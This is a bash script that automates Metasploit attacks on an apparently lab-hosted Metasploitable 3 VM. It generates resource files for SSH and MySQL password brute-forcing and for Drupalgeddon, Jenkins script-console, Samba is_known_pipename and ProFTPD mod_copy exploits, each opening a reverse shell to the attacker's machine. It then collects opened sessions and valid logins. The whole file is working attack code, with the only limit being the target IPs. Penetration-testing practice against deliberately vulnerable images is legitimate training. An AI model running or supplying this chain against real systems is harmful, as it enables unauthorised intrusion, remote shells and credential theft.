#!/bin/bash
# Kali: Part 2 on Metasploitable 3 ub1404 - five exploits that exist on this image.
set -u
T=192.168.175.135
L=192.168.175.131
D=/tmp/p2
mkdir -p $D; rm -f $D/*.log $D/*.rc

mkrc() { cat > "$D/$1.rc"; }

mkrc ssh_login <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
use auxiliary/scanner/ssh/ssh_login
set USERNAME vagrant
set PASSWORD vagrant
set STOP_ON_SUCCESS true
set CreateSession true
run
sleep 5
sessions -l
exit -y
RC

mkrc drupal <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/multi/http/drupal_drupageddon
set PAYLOAD php/meterpreter/reverse_tcp
set RPORT 80
set TARGETURI /drupal/
run
sleep 20
sessions -l
exit -y
RC

mkrc jenkins <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/multi/http/jenkins_script_console
set PAYLOAD java/meterpreter/reverse_tcp
set RPORT 8080
set TARGETURI /
run
sleep 25
sessions -l
exit -y
RC

mkrc samba <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/linux/samba/is_known_pipename
set PAYLOAD cmd/unix/reverse_bash
set RPORT 445
run
sleep 20
sessions -l
exit -y
RC

mkrc proftpd <<'RC'
setg ExitOnSession true
setg RHOSTS 192.168.175.135
setg LHOST 192.168.175.131
setg LPORT 4444
use exploit/unix/ftp/proftpd_modcopy_exec
set PAYLOAD cmd/unix/reverse_bash
set RPORT 21
set SITEPATH /var/www/html
set TARGETURI /
run
sleep 20
sessions -l
exit -y
RC

mkrc mysql <<'RC'
setg RHOSTS 192.168.175.135
use auxiliary/scanner/mysql/mysql_login
set USERNAME root
set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
set STOP_ON_SUCCESS true
set CreateSession false
run
sleep 10
exit -y
RC

for m in ssh_login drupal jenkins samba proftpd mysql; do
  echo "=== 2.$m ==="
  echo kali | sudo -S timeout -k 15 160 msfconsole -q -n -r "$D/$m.rc" </dev/null > "$D/$m.log" 2>&1
  echo "msf_rc=$? ($m)"
  grep -E "session [0-9]+ opened|Exploit completed|Exploit failed|not a compatible payload|Auxiliary module|Login Successful|no session" "$D/$m.log" | tail -4
  grep -E "^(uid=|vagrant|root|www-data)" "$D/$m.log" | head -2
  echo
done

echo "=== all sessions across the consoles ==="
grep -hE "session [0-9]+ opened" $D/*.log
echo "=== successful logins ==="
grep -hE "Login Successful|is valid" $D/mysql.log 2>/dev/null | head -5
echo "=== END PART 2 ==="
